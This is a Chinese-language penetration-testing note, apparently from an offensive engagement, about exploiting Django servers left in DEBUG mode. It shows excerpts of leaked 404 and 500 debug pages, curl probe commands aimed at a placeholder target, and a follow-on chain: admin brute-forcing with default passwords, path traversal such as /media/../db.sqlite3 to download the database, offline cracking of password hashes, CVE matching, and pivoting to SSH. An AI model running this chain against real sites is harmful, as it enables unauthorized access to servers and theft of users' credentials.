# 判据样例（实测回显摘录，供对照）

## A. 404 调试页（GET / 或不存在的路径，无需登录）
HTTP/1.1 404
... Django 默认技术 404 页 ...
DEBUG = True
URLconf
Char_boot_Done.urls
^admin/
^app/
^media/
（并列出 /app 下全部业务路由）

→ 结论：生产开 DEBUG=True；已获得完整入口地图（后台后台登录点、业务接口、media 静态目录）。

## B. 未登录 500 技术页（GET /app/agent_chat_history/）
HTTP/1.1 500
Django Version: 5.0.6
Python Version: 3.12.3
Exception Location: /var/www/html/chatapp/chatbootapp/agentview.py in get, line ...
...
NAME: '/var/www/html/chatapp/db.sqlite3'
MEDIA_ROOT: /var/www/html/chatapp/media/
LOGIN_URL: /login/
TIME_ZONE: 'Asia/Shanghai'

→ 结论：拿到绝对源码路径（可推同目录其它模块）、SQLite 库文件路径（可尝试 media/ 或静态路径穿越直下）、框架精确版本（定 CVE）、登录入口。

## 复现命令（占位）
T=https://<目标>
curl -sk --noproxy '*' -D - "$T/$(date +%s)_kbprobe" | head -60        # A: 404 URLconf
curl -sk --noproxy '*' -D - "$T/app/<view>/"   | head -120             # B: 500 技术页

## 后续利用衔接
1) URLconf 里的 admin 路由 → 后台登录爆破/默认口令（django-admin 常见 admin/admin、admin/admin123）。
2) media 绝对路径 + 已知根 → 尝试 /media/../db.sqlite3、/static/../db.sqlite3 直下库文件；拿到 db.sqlite3 即可离线读 auth_user 的 password（PBKDF2 哈希）。
3) Django 版本 -> 匹配已知 CVE，缩短试验面。
4) SQLite + 泄露的源码路径说明是单机小部署，通常同机还有 SSH/面板，作为下一步资产。